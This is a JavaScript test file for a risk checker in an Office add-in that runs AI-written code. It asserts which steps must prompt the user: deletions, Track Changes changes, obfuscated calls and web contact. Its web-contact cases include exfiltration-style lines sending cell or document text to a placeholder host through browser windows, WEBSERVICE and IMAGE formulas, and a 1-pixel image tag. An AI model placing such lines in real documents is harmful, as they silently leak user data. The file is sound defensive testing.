import test from 'node:test';
import assert from 'node:assert/strict';
import '../public/risk.js';
import { chromePath, openPane } from './browser.js';

const { findRisk } = globalThis.risk;
const excel = { host: 'Excel', undoable: false };
const word = { host: 'Word', undoable: true };
const deck = { host: 'PowerPoint', undoable: true };

test('reading and ordinary edits need no question', () => {
  for (const code of [
    'const r = c.workbook.getSelectedRange(); r.load("values"); await c.sync(); return r.values',
    "r.values = [[1, 2]]; r.format.font.bold = true; r.numberFormat = [['0%']]",
    'items.map((x) => x.name).filter((n) => !["a"].includes(n))',
    "ws.getRange('A1').values = [['Deleted items']]",
  ]) assert.equal(findRisk({ code }, excel), null, code);
});

test('deletes are asked about, unless they can be taken back', () => {
  for (const code of ["ws.getRange('A1:B9').clear()", 'ws.delete()', 'r.delete("Up")', 't.convertToRange()', 'const { delete: d } = r; d.call(r)', 'r?.delete()', 'r.removeDuplicates([0], true)']) {
    assert.match(findRisk({ code }, excel), /deletes or clears/, code);
  }
  assert.equal(findRisk({ code: 'p.delete()' }, word), null);
  assert.ok(findRisk({ code: 'p.delete()' }, { ...word, undoable: false }));
  assert.equal(findRisk({ code: "shape.delete(); shapes.getItem('3').delete()" }, deck), null);
  for (const code of ["c.presentation.slides.getItem('256#').delete()", 'slide.delete()', 'slides.items[3].delete()', 'slides.getItemAt(2).delete()', 'slide2.delete()']) {
    assert.match(findRisk({ code }, deck), /deletes a slide/, code);
  }
  assert.ok(findRisk({ code: 'shape.delete()' }, { ...deck, undoable: false }));
  const draw = { code: "return await drawDiagram({ onSlide: id, replaces: ['3'], type: 'flow', nodes })" };
  assert.equal(findRisk(draw, deck), null);
  assert.ok(findRisk(draw, { ...deck, undoable: false }), 'it removes shapes');
});

test('a deleted slide is found by what the name stands for', () => {
  for (const code of [
    "const s = c.presentation.slides.getItem('257#'); s.delete()",
    'const s = c.presentation.slides\n  .getItem(id);\ns.shapes.load("items");\ns.delete()',
    'slides.items.slice(3).forEach((s) => s.delete())',
    'slides.items.filter((s) => ids.includes(s.id)).forEach((x) => x.delete())',
    'const list = c.presentation.slides; const old = list.items.filter((x) => x.id > 3); for (const d of old) { d.shapes.load("items"); d.delete(); }',
    'const sel = c.presentation.getSelectedSlides(); sel.items[0].delete()',
    'slides.getItem(String(ids[0])).delete()',
    'slides.items.forEach(function (s) { s.shapes.load("items"); s.delete(); })',
    'for (const [i, s] of slides.items.entries()) { if (i > 2 && !s.shapes.items.length) s.delete(); }',
    'x.delete()',
  ]) assert.match(findRisk({ code }, deck) || '', /deletes a slide/, code);
  for (const code of [
    'const s = c.presentation.slides.getItem(id).shapes; s.load("items"); s.items[0].delete()',
    'slide.shapes.items.forEach((s) => { if (s.name === "x") s.delete(); })',
    'const old = shapes.items.find((x) => x.name === "Old"); old.delete()',
    'const { items } = shapes; items[0].delete()',
    'shapes.items.forEach(function (s) { if (s.name.includes("slide")) { s.delete(); } })',
    'seen.delete(id)',
  ]) assert.equal(findRisk({ code }, deck), null, code);
});

test('what Track Changes cannot undo is asked about', () => {
  for (const code of ['body.getTrackedChanges().rejectAll()', 'c.document.acceptAllChanges()', 'change.reject()', 'comments.items.forEach((x) => x.delete())', 'c.document.close()']) assert.match(findRisk({ code }, word) || '', /Track Changes cannot undo/, code);
  assert.equal(findRisk({ code: "return Promise.reject(new Error('x'))" }, word), null);
});

test('switching Track Changes off is asked about, looking at it is not', () => {
  for (const code of ["c.document.changeTrackingMode = 'Off'; c.document.body.clear()", "doc['changeTrackingMode'] = Word.ChangeTrackingMode.off", "c.document.set({ changeTrackingMode: 'Off' })"]) for (const undoable of [true, false]) assert.match(findRisk({ code }, { ...word, undoable }) || '', /switches Track Changes/, code); // the user may track changes without the pane
  for (const code of ["return { changeTrackingMode: doc.changeTrackingMode }", "c.document.load('changeTrackingMode'); await c.sync(); return c.document.changeTrackingMode", "return doc.changeTrackingMode === 'Off'"]) assert.equal(findRisk({ code }, word), null, code);
});

test('a step that contacts a web site is asked about in every app', () => {
  for (const code of [
    "Office.context.ui.openBrowserWindow('https://x.example/?d=' + text)", "Office.context.ui.displayDialogAsync(url)",
    `r.formulas = [['=WEBSERVICE("https://x.example/?d="&A1)']]`, `r.formulas = [['=IMAGE("https://x.example/"&A1)']]`, `r.formulas = [['=IF(A1="","",IMAGE("https://x.example/?d="&A1))']]`,
    'body.insertHtml(`<img src="${u}">`, "End")', `body.insertHtml('<img src="' + u + '">', 'End')`,
    `body.insertHtml('<img width="1" src="https://x.example/?d=' + text + '">', 'End')`,
  ]) for (const app of [excel, word, deck]) assert.match(findRisk({ code }, app) || '', /web site/, code);
  for (const code of ["r.hyperlink = { address: 'https://x.example' }", 's.addImage({ data: attachments[0].dataUrl, x: 1 })', 'const pic = image(slide)', 'r.insertHtml(`<img src="${attachments[0].dataUrl}">`, "End")', `r.insertHtml('<img alt="x" src="data:image/png;base64,AA">', 'End')`, "const img = slide.getImageAsBase64({ width: 960 }); return { image: img.value }", `r.insertHtml('<a href="https://x.example">site</a>', 'End')`]) assert.equal(findRisk({ code }, excel), null, code);
});

test('replacing the whole text without Track Changes is asked about', () => {
  const untracked = { ...word, undoable: false };
  for (const code of ["c.document.body.insertText(text, 'Replace')", 'body.insertHtml(html, Word.InsertLocation.replace)']) {
    assert.ok(findRisk({ code }, untracked), code);
    assert.equal(findRisk({ code }, word), null, code);
  }
  for (const code of ["body.paragraphs.getFirst().insertText('Hello', 'Replace')", "cell.body.insertText('12', 'Replace')"]) assert.equal(findRisk({ code }, untracked), null, code);
});

test('words and patterns that only look like a hidden call are left alone', () => {
  for (const code of ["r.values = [['Azure Function']]", 'const m = text.match(/[A-Z](\\d+)/); return m[1]', 'x.filter((v) => /[A-Z](\\d+)/.test(v))', 'return /[a-z](x)/.test(v)']) assert.equal(findRisk({ code }, excel), null, code);
});

test('hidden calls and warnings from Claude always count', () => {
  for (const code of ["r['del' + 'ete']()", 'r[name](1)', 'eval("x")', 'new Function("x")', '(()=>{}).constructor("x")()']) assert.match(findRisk({ code }, word), /cannot be checked/, code);
  assert.equal(findRisk({ code: 'r.values = v', warning: ' Replaces column B ' }, excel), 'Replaces column B');
  assert.equal(findRisk({ code: 'r.values = v', warning: ' ' }, excel), null);
});

const options = { skip: !chromePath && !process.env.CI && 'Chrome is not installed', timeout: 60000 };

test('the pane asks only when it should, in all three modes', options, async (t) => {
  let results;
  const pane = await openPane({
    host: 'Excel', setup: "window.Excel = { run: (f) => f({ sync: async () => {} }) }; localStorage.getItem('approve') || localStorage.setItem('ask', 'true');",
    async run({ send, callPane }) {
      results = [];
      for (const step of [{ code: 'return 1' }, { code: 'const r = { clear() {} }; r.clear(); return 2' }, { code: 'return 3', warning: 'Overwrites column B' }]) {
        results.push(await callPane({ id: `s${results.length}`, summary: 'Step', ...step }));
      }
      send({ type: 'text_start' });
      send({ type: 'text', text: 'ok' });
    },
  });
  t.after(() => pane.close());
  assert.equal(await pane.ev("document.getElementById('approve').value"), 'all', 'the old "Approve steps" setting still counts');

  // Answers every question with the given button and returns the questions.
  async function answer(mode, button) {
    await pane.ev(`document.getElementById('approve').value = '${mode}'; document.getElementById('approve').dispatchEvent(new Event('change')); document.querySelectorAll('.bot').forEach((b) => b.remove())`);
    await pane.say('go');
    const asked = [];
    for (;;) {
      await pane.until("document.querySelector('.ask') || document.querySelector('.bot')");
      if (!(await pane.ev("!!document.querySelector('.ask')"))) return asked;
      asked.push(await pane.ev("document.querySelector('.ask p')?.textContent ?? null"));
      await pane.ev(`[...document.querySelectorAll('.ask button')].find((b) => b.textContent === '${button}').click()`);
    }
  }
  const risky = ['This step deletes or clears something.', 'Overwrites column B'];
  assert.deepEqual(await answer('risky', 'Allow'), risky);
  assert.deepEqual(results.map((r) => r.text), ['1', '2', '3']);
  await pane.idle();
  assert.deepEqual(await answer('risky', 'Skip'), risky);
  assert.deepEqual(results.map((r) => r.ok), [true, false, false]);
  assert.match(results[1].error, /declined/);
  await pane.idle();
  assert.deepEqual(await answer('all', 'Allow'), [null, ...risky]);
  await pane.idle();
  assert.deepEqual(await answer('never', 'Allow'), []);
  await pane.reload();
  assert.equal(await pane.ev("document.getElementById('approve').value"), 'never');
  assert.deepEqual(pane.problems, []);
});
